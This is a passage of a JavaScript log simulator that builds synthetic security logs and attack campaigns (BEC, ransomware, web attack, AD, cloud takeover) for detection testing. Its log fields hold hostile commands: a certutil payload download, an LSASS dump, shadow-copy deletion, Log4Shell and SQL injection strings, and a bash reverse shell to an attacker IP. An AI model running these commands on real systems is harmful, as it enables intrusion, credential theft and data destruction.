      return panTraffic({ src: externalIp(), dst: NET.dmz(), dport: pick([22, 445, 3389, 23]), action: "deny", subtype: "drop", app: "not-applicable", rule: "deny-inbound-default", from: "untrust", to: "dmz", bytesOut: 74, bytesIn: 0, srcloc: pick(HOSTILE)[0], dstloc: "10.0.0.0-10.255.255.255", category: "any" });
  }
}

function bgIds() {
  switch (ri(0, 3)) {
    case 0: return suricata({ event_type: "dns", src_ip: NET.wks(), src_port: ri(30000, 64000), dest_ip: "10.20.0.10", dest_port: 53, proto: "UDP", dns: { type: "query", id: ri(1, 65000), rrname: pick(SAAS), rrtype: "A", tx_id: 0 } });
    case 1: return suricata({ event_type: "tls", src_ip: NET.wks(), src_port: ri(30000, 64000), dest_ip: externalIp(), dest_port: 443, proto: "TCP", tls: { subject: `CN=${pick(SAAS)}`, sni: pick(SAAS), version: "TLS 1.3" } });
    case 2: return suricata({ event_type: "flow", src_ip: NET.wks(), src_port: ri(30000, 64000), dest_ip: externalIp(), dest_port: 443, proto: "TCP", app_proto: "tls", flow: { pkts_toserver: ri(5, 90), pkts_toclient: ri(5, 120), bytes_toserver: ri(800, 9000), bytes_toclient: ri(2000, 90000), state: "closed", reason: "timeout" } });
    default: return suricata({ event_type: "http", src_ip: NET.wks(), src_port: ri(30000, 64000), dest_ip: externalIp(), dest_port: 80, proto: "TCP", http: { hostname: "update.microsoft.com", url: "/v11/3/windowsupdate/", http_method: "GET", status: 200, length: ri(500, 9000), http_user_agent: "Windows-Update-Agent" } });
  }
}

function bgProxy(ioc) {
  const p = person();
  if (ioc) {
    const d = badDomain();
    return zscalerWeb({ p, url: `${d}/${pick(["gate.php", "c2/beacon", "update.bin"])}`, host: d, action: "Blocked", cat: "Malicious Content", supercat: "Security", threat: "Win32.Backdoor.CobaltStrike", risk: 100, app: "General Browsing" });
  }
  const host = pick(SAAS);
  return zscalerWeb({ p, url: `${host}/${pick(["", "mail/inbox", "api/v2/me", "sites/finance/Shared Documents"])}`, host, cat: pick(["Professional Services", "Web-based Email", "Online Services"]), app: pick(["Office365", "GitHub", "Salesforce", "General Browsing"]) });
}

function bgDns(ioc) {
  const p = person();
  return ioc
    ? umbrella({ p, wks: pick(WKS), domain: badDomain(), action: "Blocked", cats: "Malware,Command and Control" })
    : umbrella({ p, wks: pick(WKS), domain: pick(SAAS), qtype: pick(["1 (A)", "1 (A)", "28 (AAAA)", "65 (HTTPS)"]) });
}

function bgWeb(ioc) {
  const src = ioc ? badIp() : externalIp();
  if (chance(0.3)) {
    return cloudflare({ ClientIP: src, ClientCountry: "us", ClientRequestMethod: "GET", ClientRequestURI: pick(["/", "/products", "/cart", "/api/v1/catalog"]),
      ClientRequestUserAgent: "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) Safari/605.1.15", EdgeResponseStatus: 200, OriginResponseStatus: 200, WAFAction: "unknown", EdgeResponseBytes: ri(800, 90000), ClientRequestProtocol: "HTTP/2" });
  }
  return nginx(pick(WEB), src, pick(["GET", "GET", "GET", "POST"]), pick(["/", "/products", "/api/v1/catalog", "/api/v1/cart", "/static/app.js", "/health", "/login"]),
    pick([200, 200, 200, 204, 301, 304, 404]), ri(0, 45000), pick(["Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0", "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5) Safari/604.1"]));
}

function bgWindows() {
  const p = person();
  const wks = pick(WKS);
  switch (ri(0, 6)) {
    case 0: return winSec(pick(DC), 4624, { LogonType: 3, TargetUserName: p.u, TargetDomainName: DOMAIN, IpAddress: NET.wks(), IpPort: String(ri(30000, 64000)), LogonProcessName: "Kerberos", AuthenticationPackageName: "Kerberos", WorkstationName: wks.toUpperCase() });
    case 1: return winSec(pick(DC), 4768, { TargetUserName: p.u, TargetDomainName: DOMAIN, ServiceName: "krbtgt", IpAddress: `::ffff:${NET.wks()}`, TicketEncryptionType: "0x12", Status: "0x0" });
    case 2: return winSec(wks, 4624, { LogonType: 2, TargetUserName: p.u, TargetDomainName: DOMAIN, IpAddress: "127.0.0.1", LogonProcessName: "User32", AuthenticationPackageName: "Negotiate", WorkstationName: wks.toUpperCase() });
    case 3: return winProcess(wks, p.u, pick(["C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "C:\\Users\\" + p.u + "\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe"]), "\"app.exe\"");
    case 4: return sysmon(wks, 3, { Image: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", User: `${DOMAIN}\\${p.u}`, Protocol: "tcp", Initiated: "true", SourceIp: NET.wks(), SourcePort: String(ri(30000, 64000)), DestinationIp: externalIp(), DestinationPort: "443", DestinationHostname: pick(SAAS) });
    case 5: return winSec("file-01", 5140, { SubjectUserName: p.u, SubjectDomainName: DOMAIN, ShareName: pick(["\\\\*\\Finance", "\\\\*\\Shared", "\\\\*\\HR"]), IpAddress: NET.wks(), AccessMask: "0x1" });
    default: return winSec(pick(DC), 4769, { TargetUserName: `${p.u}@${DOMAIN}`, ServiceName: pick(["cifs/file-01", "HTTP/intranet", "LDAP/dc-01"]), IpAddress: `::ffff:${NET.wks()}`, TicketEncryptionType: "0x12", Status: "0x0" });
  }
}

function bgEndpoint(ioc) {
  const p = person();
  if (ioc) {
    return falconDetection({ host: pick(WKS), user: p.u, name: "Known Malicious File", desc: "A file with a hash on a threat-intelligence blocklist was written to disk.", sev: 4,
      file: "invoice_8821.exe", cmd: `"C:\\Users\\${p.u}\\Downloads\\invoice_8821.exe"`, sha: badHash(), tactic: "Execution", technique: "User Execution", disposition: "Quarantined file" });
  }
  return chance(0.5) ? falconAudit(pick(["lokafor", "cmendes"]), "userAuthenticate")
    : winProcess(pick(SERVERS), pick(SERVICE), "C:\\Program Files\\Veeam\\Backup and Replication\\Backup\\Veeam.Backup.Manager.exe", "Veeam.Backup.Manager.exe -JobId nightly", "C:\\Windows\\System32\\services.exe");
}

function bgLinux(ioc) {
  const host = pick(LINUX);
  const src = ioc ? badIp() : NET.srv();
  switch (ri(0, 3)) {
    case 0: return sshd(host, `Accepted publickey for ${pick(["deploy", "ansible", "lokafor"])} from ${src} port ${ri(30000, 64000)} ssh2: ED25519 SHA256:${hexHash(43)}`);
    case 1: return sudo(host, pick(["deploy", "lokafor"]), pick(["/usr/bin/systemctl restart nginx", "/usr/bin/apt-get update", "/usr/bin/journalctl -u app"]));
    case 2: return bsd(78, host, `CRON[${ri(1000, 65000)}]: (root) CMD (/usr/local/bin/backup.sh)`);
    default: return sshd(host, `Disconnected from user ${pick(["deploy", "ansible"])} ${src} port ${ri(30000, 64000)}`);
  }
}

function bgIdentity() {
  const p = person();
  switch (ri(0, 3)) {
    case 0: return okta("user.session.start", p, { display: "User login to Okta" });
    case 1: return okta("user.authentication.auth_via_mfa", p, { display: "Authentication of user via MFA", extra: { authenticationContext: { authenticationStep: 1 } } });
    case 2: return entraSignIn(p, { app: pick(["Office 365 Exchange Online", "Microsoft Teams", "Office 365 SharePoint Online"]) });
    default: return duo(p);
  }
}

function bgEmail(ioc) {
  const p = person();
  // TAP reports only threats, so it speaks when there is one to report.
  if (ioc) return proofpoint("messagesBlocked", { threatType: "attachment", threatStatus: "active", sender: `billing@${badDomain()}`, recipient: p.mail, subject: "Overdue invoice " + ri(10000, 99999), messageID: `<${hexHash(12)}@invoice.example>`, threatID: hexHash(64), classification: "malware", senderIP: badIp(), QID: hexHash(8), malwareScore: 100, phishScore: 0 });
  switch (ri(0, 3)) {
    case 0: return m365("MailItemsAccessed", p, "Exchange", { MailboxOwnerUPN: p.mail, LogonType: 0, ClientInfoString: "Client=OWA" }, NET.egress);
    case 1: return spFile("FileAccessed", p, pick(["Q3 plan.docx", "budget.xlsx", "roadmap.pptx"]), NET.egress);
    case 2: return m365("UserLoggedIn", p, "AzureActiveDirectory", { ApplicationId: "00000002-0000-0ff1-ce00-000000000000" }, NET.egress);
    default: return m365("Send", p, "Exchange", { MailboxOwnerUPN: p.mail, LogonType: 0, ClientInfoString: "Client=OWA", Item: { Subject: pick(["Re: Q3 numbers", "Meeting notes", "Updated deck", "Lunch?"]), SizeInBytes: ri(8000, 900000) } }, NET.egress);
  }
}

function bgCloud(ioc) {
  // GuardDuty reports only findings, so it speaks when there is one: an
  // instance calling an address on a custom threat list.
  if (ioc) {
    const bad = badIp();
    return guardduty("UnauthorizedAccess:EC2/MaliciousIPCaller.Custom", 5, `Outbound traffic to an IP address on a custom threat list.`,
      `EC2 instance is communicating with ${bad}, an IP address on the custom threat list corp-threat-intel.`,
      { resourceType: "Instance", instanceDetails: { instanceId: `i-0${hexHash(16)}` }, remoteIpDetails: { ipAddressV4: bad } });
  }
  switch (ri(0, 3)) {
    case 0: return cloudtrail("ec2.amazonaws.com", "DescribeInstances", { user: "deploy-bot", ip: NET.egress });
    // Management events — what a trail records by default. S3 object reads are
    // data events a trail only logs when asked, and at an app's volume they are
    // what the bulk-download rules exist to count.
    case 1: return cloudtrail("monitoring.amazonaws.com", "DescribeAlarms", { user: "grafana-reader", ip: NET.egress, req: { maxRecords: 100 } });
    case 2: return cloudtrail("sts.amazonaws.com", "AssumeRole", { user: "ci-runner", ip: NET.egress, req: { roleArn: `arn:aws:iam::${AWS_ACCOUNT}:role/deploy`, roleSessionName: "ci" } });
    default: return cloudtrail("signin.amazonaws.com", "ConsoleLogin", { user: "lokafor", ip: NET.egress, resp: { ConsoleLogin: "Success" }, extra: { additionalEventData: { MFAUsed: "Yes" } }, ua: "Mozilla/5.0" });
  }
}

function bgInfra() {
  const p = pick(PEOPLE.filter((x) => x.dept === "IT"));
  return chance(0.5)
    ? vcenter("UserLoginSessionEvent", "info", `${DOMAIN}\\${p.u}`, `User ${DOMAIN}\\${p.u}@${NET.wks()} logged in as VMware vim-java 1.0`)
    : mssql("Logon", `Login succeeded for user '${DOMAIN}\\svc_sql'. Connection made using Windows authentication. [CLIENT: ${NET.srv()}]`);
}

/** Background families: what the Log Simulator page lists and how much of the stream each is. */
export const ESTATE_FAMILIES = [
  { key: "firewall", fn: bgFirewall, weight: 26, label: "Firewalls", description: "Palo Alto PAN-OS, FortiGate, Cisco ASA and Check Point traffic: allowed sessions and denied inbound probes" },
  { key: "windows", fn: bgWindows, weight: 18, label: "Windows and Active Directory", description: "Domain controller logons and Kerberos, workstation logons, Sysmon process and network events, file-share access (NXLog JSON)" },
  { key: "identity", fn: bgIdentity, weight: 10, label: "Identity", description: "Okta sign-ins and MFA, Microsoft Entra ID sign-ins, Duo pushes" },
  { key: "proxy", fn: bgProxy, weight: 9, label: "Web proxy", description: "Zscaler Internet Access web transactions" },
  { key: "dns", fn: bgDns, weight: 8, label: "DNS", description: "Cisco Umbrella DNS queries" },
  { key: "web", fn: bgWeb, weight: 8, label: "Web and WAF", description: "nginx access logs on the web servers and Cloudflare edge requests" },
  { key: "email", fn: bgEmail, weight: 6, label: "Email and Microsoft 365", description: "Exchange Online and SharePoint activity; Proofpoint TAP blocked messages when IOCs are mixed in" },
  { key: "linux", fn: bgLinux, weight: 6, label: "Linux servers", description: "OpenSSH, sudo and cron on the web, app and bastion hosts" },
  { key: "ids", fn: bgIds, weight: 4, label: "Network IDS", description: "Suricata DNS, TLS, HTTP and flow records" },
  { key: "cloud", fn: bgCloud, weight: 3, label: "AWS", description: "CloudTrail API calls and console sign-ins; GuardDuty findings when IOCs are mixed in" },
  { key: "endpoint", fn: bgEndpoint, weight: 1, label: "Endpoint (EDR)", description: "CrowdStrike Falcon console activity and detections" },
  { key: "infra", fn: bgInfra, weight: 1, label: "Servers and virtualisation", description: "SQL Server logons and VMware vCenter sessions" },
];

// ══════════════════════════════════════════════════════════════════════════════
// Attack campaigns — each a chain an analyst would recognise, built from the
// estate's own products, aimed at the shipped rules that name them and the
// playbooks those rules trigger.
// ══════════════════════════════════════════════════════════════════════════════
const attacker = () => (chance(0.7) && IOC_READY() ? badIp() : externalIp());
const IOC_READY = () => IOC_POOL.ip.length > 0;

/** Phishing → credential theft → MFA fatigue → mailbox takeover (BEC). */
function campPhishToBec() {
  const p = person(); const ip = attacker(); const geo = pick(HOSTILE);
  const lure = `${pick(["secure-login", "m365-verify", "sso-portal"])}${ri(10, 99)}.example`;
  const url = `https://${lure}/session/verify?u=${hexHash(10)}`;
  const out = [
    proofpoint("messagesDelivered", { threatType: "url", threatStatus: "active", sender: `it-helpdesk@${lure}`, recipient: p.mail, subject: "Action required: your password expires today", messageID: `<${hexHash(12)}@${lure}>`, threatID: hexHash(64), classification: "phish", senderIP: externalIp(), QID: hexHash(8), malwareScore: 0, phishScore: ri(90, 100), threatURL: url }),
    proofpoint("clicksPermitted", { threatType: "url", sender: `it-helpdesk@${lure}`, recipient: p.mail, clickIP: NET.wks(), url, classification: "phish", threatID: hexHash(64), userAgent: "Mozilla/5.0" }),
    zscalerWeb({ p, url: `${lure}/session/verify`, host: lure, cat: "Newly Registered Domains", supercat: "Miscellaneous", risk: 72, method: "POST" }),
  ];
  for (let i = 0; i < ri(9, 14); i++) out.push(okta("system.push.send_factor_verify_push", p, { ip, geo, display: "Push notification sent for verification", severity: "INFO" }));
  for (let i = 0; i < ri(3, 6); i++) out.push(duo(p, { result: "denied", reason: "user_mistake", ip, geo }));
  out.push(duo(p, { result: "success", reason: "user_approved", ip, geo }));
  out.push(okta("user.session.start", p, { ip, geo, display: "User login to Okta", extra: { debugContext: { debugData: { behaviors: "{New Geo-Location=POSITIVE, New Device=POSITIVE, Velocity=POSITIVE}", risk: "{level=HIGH}" } } } }));
  out.push(entraSignIn(p, { ip, geo, risk: "high", riskState: "atRisk" }));
  out.push(m365("New-InboxRule", p, "Exchange", { ObjectId: `${p.mail}\\.`, Parameters: [{ Name: "Name", Value: "." }, { Name: "SubjectOrBodyContainsWords", Value: "invoice;payment;wire;bank" }, { Name: "MoveToFolder", Value: "RSS Feeds" }, { Name: "MarkAsRead", Value: "True" }, { Name: "StopProcessingRules", Value: "True" }] }, ip));
  out.push(m365("Set-Mailbox", p, "Exchange", { ObjectId: p.mail, Parameters: [{ Name: "Identity", Value: p.mail }, { Name: "ForwardingSmtpAddress", Value: `smtp:${p.u}.archive@freemail.example` }, { Name: "DeliverToMailboxAndForward", Value: "False" }] }, ip));
  for (let i = 0; i < ri(3, 6); i++) out.push(m365("MailItemsAccessed", p, "Exchange", { MailboxOwnerUPN: p.mail, LogonType: 0, ClientInfoString: "Client=REST;Client=RESTSystem;;" }, ip));
  out.push(proofpoint("messagesDelivered", { threatType: "impostor", threatStatus: "active", sender: `${EXEC.u}.ceo@freemail.example`, recipient: pick(PEOPLE.filter((x) => x.dept === "Finance")).mail, subject: `Urgent wire transfer - ${EXEC.name}`, messageID: `<${hexHash(12)}@freemail.example>`, threatID: hexHash(64), classification: "impostor", impostorScore: ri(90, 100), senderIP: externalIp(), QID: hexHash(8), malwareScore: 0, phishScore: 0 }));
  return out;
}

/** Ransomware: macro → encoded PowerShell → credential dump → PsExec → shadow copies → encryption. */
function campRansomware() {
  const p = person(); const wks = pick(WKS); const c2 = attacker(); const c2dom = IOC_READY() ? badDomain() : `cdn-${hexHash(6)}.example`;
  const fam = pick([["LockBit", ".lockbit"], ["BlackCat", ".alphv"], ["Akira", ".akira"]]);
  const office = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE";
  const ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";
  const out = [
    proofpoint("messagesDelivered", { threatType: "attachment", threatStatus: "active", sender: `accounts@supplier-${ri(10, 99)}.example`, recipient: p.mail, subject: "Remittance advice", messageID: `<${hexHash(12)}@supplier.example>`, threatID: hexHash(64), classification: "malware", senderIP: externalIp(), QID: hexHash(8), malwareScore: ri(70, 95), phishScore: 0 }),
    winProcess(wks, p.u, ps, "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", office),
    winProcess(wks, p.u, "C:\\Windows\\System32\\certutil.exe", `certutil.exe -urlcache -split -f http://${c2dom}/stage2.dll C:\\Users\\Public\\stage2.dll`, ps),
    umbrella({ p, wks, domain: c2dom, cats: "Newly Seen Domains" }),
    panThreat({ src: NET.wks(), dst: c2, dport: 443, subtype: "spyware", threat: "Cobalt Strike Beacon Command and Control Traffic Detection(86246)", severity: "critical", action: "alert", app: "ssl", from: "trust", to: "untrust", srcloc: "10.0.0.0-10.255.255.255", dstloc: pick(HOSTILE)[0], category: "command-and-control", direction: "client-to-server" }),
    suricataAlert(NET.wks(), c2, 443, 2027863, "ET MALWARE Cobalt Strike Beacon Observed", "Malware Command and Control Activity Detected"),
    falconDetection({ host: wks, user: p.u, name: "Credential Access via OS Credential Dumping", desc: "A process attempted to read LSASS memory. Review the process tree.", sev: 5,
      file: "rundll32.exe", cmd: "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 664 C:\\Users\\Public\\lsass.dmp full", tactic: "Credential Access", technique: "OS Credential Dumping", path: "\\Device\\HarddiskVolume3\\Windows\\System32" }),
    sysmon(wks, 10, { SourceImage: "C:\\Windows\\System32\\rundll32.exe", TargetImage: "C:\\Windows\\System32\\lsass.exe", GrantedAccess: "0x1010", SourceUser: `${DOMAIN}\\${p.u}` }),
    winSec("file-01", 4624, { LogonType: 3, TargetUserName: "adm-cmendes", TargetDomainName: DOMAIN, IpAddress: NET.wks(), IpPort: String(ri(30000, 64000)), LogonProcessName: "NtLmSsp", AuthenticationPackageName: "NTLM", WorkstationName: wks.toUpperCase() }),
    winSec("file-01", 5145, { SubjectUserName: "adm-cmendes", SubjectDomainName: DOMAIN, ShareName: "\\\\*\\ADMIN$", RelativeTargetName: "PSEXESVC.exe", IpAddress: NET.wks(), AccessMask: "0x2" }),
    nx("file-01", { Channel: "System", EventID: 7045, ServiceName: "PSEXESVC", ImagePath: "%SystemRoot%\\PSEXESVC.exe", ServiceType: "user mode service", StartType: "demand start", AccountName: "LocalSystem", SubjectUserName: "adm-cmendes" }),
    mdeAlert({ host: "file-01", user: "adm-cmendes", title: "Ransomware behavior detected in the file system", category: "Ransomware", severity: "High", file: "svchost64.exe", cmd: "C:\\ProgramData\\svchost64.exe -enc -path \\\\file-01\\Finance" }),
    winProcess("file-01", "adm-cmendes", "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", "C:\\ProgramData\\svchost64.exe"),
    winProcess("file-01", "adm-cmendes", "C:\\Windows\\System32\\wbadmin.exe", "wbadmin.exe delete catalog -quiet", "C:\\ProgramData\\svchost64.exe"),
  ];
  for (const f of ["Q4-forecast.xlsx", "payroll-2026.xlsx", "board-minutes.docx", "contracts.zip"]) {
    out.push(sysmon("file-01", 11, { Image: "C:\\ProgramData\\svchost64.exe", TargetFilename: `D:\\Shares\\Finance\\${f}${fam[1]}`, User: `${DOMAIN}\\adm-cmendes` }));
  }
  out.push(sysmon("file-01", 11, { Image: "C:\\ProgramData\\svchost64.exe", TargetFilename: `D:\\Shares\\Finance\\README-${fam[0].toUpperCase()}.txt`, User: `${DOMAIN}\\adm-cmendes` }));
  out.push(falconDetection({ host: wks, user: p.u, name: `${fam[0]} Ransomware`, desc: `A process encrypted many files and dropped a ${fam[0]} ransom note.`, sev: 5, file: "svchost64.exe", cmd: "C:\\ProgramData\\svchost64.exe", tactic: "Impact", technique: "Data Encrypted for Impact" }));
  out.push(nx("file-01", { Channel: "Security", EventID: 1102, SourceName: "Microsoft-Windows-Eventlog", SubjectUserName: "adm-cmendes", SubjectDomainName: DOMAIN }));
  return out;
}

/** Password spray against Okta and Entra ID from one address, then a hit. */
function campPasswordSpray() {
  const ip = attacker(); const geo = pick(HOSTILE);
  const targets = [...PEOPLE].sort(() => rnd() - 0.5).slice(0, ri(10, 12));
  const out = [];
  for (const p of targets) {
    out.push(okta("user.session.start", p, { ip, geo, result: "FAILURE", reason: "INVALID_CREDENTIALS", severity: "WARN", display: "User login to Okta", ua: "python-requests/2.32.3" }));
    out.push(entraSignIn(p, { ip, geo, errorCode: 50126, failure: "Invalid username or password or Invalid on-premise username or password.", app: "Azure Active Directory PowerShell", ua: "python-requests/2.32.3" }));
    out.push(m365("UserLoginFailed", p, "AzureActiveDirectory", { LogonError: "InvalidPassword", UserAgent: "python-requests/2.32.3", ExtendedProperties: [{ Name: "UserAgent", Value: "python-requests/2.32.3" }, { Name: "RequestType", Value: "OAuth2:Token" }] }, ip));
  }
  const hit = pick(targets);
  out.push(okta("user.session.start", hit, { ip, geo, display: "User login to Okta", ua: "python-requests/2.32.3" }));
  out.push(entraSignIn(hit, { ip, geo, risk: "high", riskState: "atRisk", app: "Azure Active Directory PowerShell", ua: "python-requests/2.32.3" }));
  return out;
}

/** VPN brute force across all three gateways, ending in a session. */
function campVpnBruteForce() {
  const ip = attacker(); const p = person();
  const out = [];
  for (let i = 0; i < ri(8, 12); i++) out.push(panGlobalProtect({ user: p.u, src: ip, status: "failure", reason: "Authentication failed: Invalid username or password", country: pick(HOSTILE)[1] }));
  for (let i = 0; i < ri(6, 10); i++) out.push(fortiVpnLogin({ user: p.u, src: ip, ok: false }));
  for (let i = 0; i < ri(6, 10); i++) out.push(asaVpnFail(p.u, ip));
  out.push(asaVpnOk(p.u, ip));
  return out;
}

/** Perimeter scan, then Log4Shell and Fortinet SSL-VPN exploitation attempts. */
function campScanAndExploit() {
  const ip = attacker(); const target = NET.dmz();
  const out = [];
  for (const port of [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 1433, 3306, 3389, 5432, 5900, 8080, 8443].slice(0, ri(14, 20))) {
    out.push(panTraffic({ src: ip, dst: target, dport: port, action: "deny", subtype: "drop", app: "not-applicable", rule: "deny-inbound-default", from: "untrust", to: "dmz", bytesOut: 74, bytesIn: 0, srcloc: pick(HOSTILE)[0], dstloc: "10.0.0.0-10.255.255.255", category: "any" }));
  }
  for (let i = 0; i < 4; i++) out.push(asaDeny(ip, NET.dmz(), pick([445, 3389, 1433])));
  out.push(suricataAlert(ip, target, 443, 2010937, "ET SCAN Suspicious inbound to mySQL port 3306", "Potentially Bad Traffic", 2));
  out.push(panThreat({ src: ip, dst: target, dport: 443, threat: "Apache Log4j Remote Code Execution Vulnerability(91991)", url: "shop.corp.example/api/login" }));
  out.push(suricataAlert(ip, target, 443, 2034647, "ET EXPLOIT Apache log4j RCE Attempt (CVE-2021-44228)", "Attempted Administrator Privilege Gain"));
  out.push(nginx("web-01", ip, "GET", "/api/login", 400, 162, "${jndi:ldap://" + ip + ":1389/Exploit}"));
  out.push(fortiIps({ src: ip, dst: NET.branch(), attack: "Fortinet.FortiOS.SSL.VPN.Heap.Buffer.Overflow", ref: "http://www.fortinet.com/ids/VID103812 CVE-2023-27997" }));
  return out;
}

/** Web application attack: WAF-blocked SQL injection, one that reaches the origin, then a web shell. */
function campWebAppAttack() {
  const ip = attacker();
  const out = [];
  for (const q of ["?q=1'+UNION+SELECT+username,password+FROM+users--", "?id=1'+OR+'1'='1", "?file=../../../../etc/passwd", "?q=<script>alert(document.cookie)</script>"]) {
    out.push(cloudflare({ Action: "block", ClientIP: ip, ClientCountry: pick(HOSTILE)[1].toLowerCase(), ClientRequestMethod: "GET", ClientRequestPath: "/search", ClientRequestQuery: q, RuleID: String(ri(100000, 100999)), Source: "waf", ClientRequestUserAgent: "sqlmap/1.8.5#stable (https://sqlmap.org)", EdgeResponseStatus: 403 }));
  }
  const web = pick(WEB);
  out.push(nginx(web, ip, "GET", "/api/v1/products?id=1%27%20UNION%20SELECT%20username,password_hash%20FROM%20users--", 200, 18233, "sqlmap/1.8.5#stable (https://sqlmap.org)"));
  out.push(nginx(web, ip, "GET", "/../../../../etc/passwd", 404, 162, "sqlmap/1.8.5#stable (https://sqlmap.org)"));
  out.push(nginx(web, ip, "POST", "/wp-content/uploads/2026/12/cmd.php", 200, 128, "Mozilla/5.0"));
  out.push(nginx(web, ip, "GET", "/wp-content/uploads/2026/12/cmd.php?cmd=id;uname+-a", 200, 211, "Mozilla/5.0"));
  out.push(bsd(85, web, `bash: www-data : COMMAND=/bin/bash -i >& /dev/tcp/${ip}/4444 0>&1`));
  out.push(mdeAlert({ host: web, user: "www-data", title: "Suspicious reverse shell activity", category: "Execution", severity: "High", file: "bash", cmd: `/bin/bash -i >& /dev/tcp/${ip}/4444 0>&1`, source: "WindowsDefenderAtp" }));
  return out;
}

/** Active Directory attack: Kerberoasting, DCSync and a new Domain Admin. */
function campAdAttack() {
  const p = person(); const src = NET.wks(); const dc = pick(DC);
  const out = [];
  for (const spn of ["MSSQLSvc/db-01.corp.example:1433", "HTTP/intranet.corp.example", "CIFS/file-01.corp.example", "exchangeMDB/mail.corp.example", "TERMSRV/jump-01.corp.example"]) {
    out.push(winSec(dc, 4769, { TargetUserName: `${p.u}@${DOMAIN}.EXAMPLE`, ServiceName: spn.split("/")[0] === "MSSQLSvc" ? "svc_sql" : spn, IpAddress: `::ffff:${src}`, TicketEncryptionType: "0x17", TicketOptions: "0x40810000", Status: "0x0" }));
  }
  out.push(winSec(dc, 4662, { SubjectUserName: p.u, SubjectDomainName: DOMAIN, ObjectServer: "DS", ObjectType: "%{19195a5b-6da0-11d0-afd3-00c04fd930c9}", AccessMask: "0x100", Properties: "%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2} Replicating Directory Changes All {19195a5b-6da0-11d0-afd3-00c04fd930c9}" }));
  out.push(winSec(dc, 4720, { SubjectUserName: p.u, SubjectDomainName: DOMAIN, TargetUserName: "svc_helpdesk2", TargetDomainName: DOMAIN, SamAccountName: "svc_helpdesk2" }));
  out.push(winSec(dc, 4728, { SubjectUserName: p.u, SubjectDomainName: DOMAIN, MemberName: `CN=svc_helpdesk2,OU=Service,DC=corp,DC=example`, TargetUserName: "Domain Admins", TargetDomainName: DOMAIN }));
  out.push(winSec(dc, 4624, { LogonType: 10, TargetUserName: "svc_backup", TargetDomainName: DOMAIN, IpAddress: src, IpPort: String(ri(30000, 64000)), LogonProcessName: "User32", AuthenticationPackageName: "Negotiate", WorkstationName: "JUMP-01" }));
  return out;
}

/** AWS account takeover: root console login without MFA, admin keys, a public bucket, logging stopped. */
function campCloudTakeover() {
  const ip = attacker();
  return [
    cloudtrail("signin.amazonaws.com", "ConsoleLogin", { type: "Root", ip, resp: { ConsoleLogin: "Success" }, extra: { additionalEventData: { MFAUsed: "No", MobileVersion: "No" } }, ua: "Mozilla/5.0 (X11; Linux x86_64) Firefox/133.0" }),
    cloudtrail("iam.amazonaws.com", "CreateUser", { type: "Root", ip, req: { userName: "backup-sync" } }),
    cloudtrail("iam.amazonaws.com", "AttachUserPolicy", { type: "Root", ip, req: { userName: "backup-sync", policyArn: "arn:aws:iam::aws:policy/AdministratorAccess" } }),
    cloudtrail("iam.amazonaws.com", "CreateAccessKey", { user: "backup-sync", ip, req: { userName: "backup-sync" }, resp: { accessKey: { accessKeyId: `AKIA${hexHash(16).toUpperCase()}`, status: "Active", userName: "backup-sync" } } }),
    cloudtrail("s3.amazonaws.com", "PutBucketAcl", { user: "backup-sync", ip, req: { bucketName: "corp-finance-exports", AccessControlPolicy: { AccessControlList: { Grant: { Grantee: { URI: "http://acs.amazonaws.com/groups/global/AllUsers" }, Permission: "READ" } } }, "x-amz-acl": "public-read" } }),
    cloudtrail("ec2.amazonaws.com", "AuthorizeSecurityGroupIngress", { user: "backup-sync", ip, req: { groupId: `sg-0${hexHash(16)}`, ipPermissions: { items: [{ ipProtocol: "tcp", fromPort: 22, toPort: 22, ipRanges: { items: [{ cidrIp: "0.0.0.0/0" }] } }] } } }),
    cloudtrail("cloudtrail.amazonaws.com", "StopLogging", { user: "backup-sync", ip, req: { name: `arn:aws:cloudtrail:us-east-1:${AWS_ACCOUNT}:trail/org-trail` } }),
    guardduty("UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS", 8, "Credentials for instance role used from an external IP address.", `Credentials created exclusively for an EC2 instance are being used from external IP address ${ip}.`, { resourceType: "AccessKey", accessKeyDetails: { userName: "backup-sync", userType: "IAMUser" } }),
    guardduty("Stealth:IAMUser/CloudTrailLoggingDisabled", 5, "AWS CloudTrail trail org-trail was disabled.", "The CloudTrail trail org-trail was disabled by backup-sync."),
  ];
}

/** Departing employee exfiltration: mass SharePoint downloads, uploads to personal storage, large outbound transfer. */
function campInsiderExfil() {
  const p = pick(PEOPLE.filter((x) => ["Engineering", "Sales", "Finance"].includes(x.dept)));
  const out = [];
  for (let i = 0; i < ri(110, 140); i++) {
    out.push(spFile("FileDownloaded", p, `${pick(["customer-list", "pricing", "design", "pipeline", "contract"])}-${ri(100, 999)}.${pick(["xlsx", "pdf", "docx", "zip"])}`, NET.egress));
  }
  for (let i = 0; i < 3; i++) {
    out.push(zscalerWeb({ p, url: "drive.personal-cloud.example/upload", host: "drive.personal-cloud.example", cat: "Personal Cloud Storage", supercat: "Productivity", method: "POST", reqsize: ri(200e6, 900e6), respsize: ri(300, 900), app: "Personal Cloud Storage" }));
  }
  out.push(panTraffic({ src: NET.wks(), dst: externalIp(), dport: 443, app: "ssl", user: `${DOMAIN.toLowerCase()}\\${p.u}`, bytesOut: ri(4e9, 9e9), bytesIn: ri(1e5, 9e5), category: "online-storage-and-backup" }));
  out.push(sysmon(pick(WKS), 11, { Image: "C:\\Windows\\explorer.exe", TargetFilename: `E:\\export\\${p.dept}-all.zip`, User: `${DOMAIN}\\${p.u}` }));
  return out;
}

/** C2 over DNS: a beaconing workstation and long encoded TXT lookups. */
function campDnsC2() {
  const p = person(); const wks = pick(WKS); const c2 = attacker();
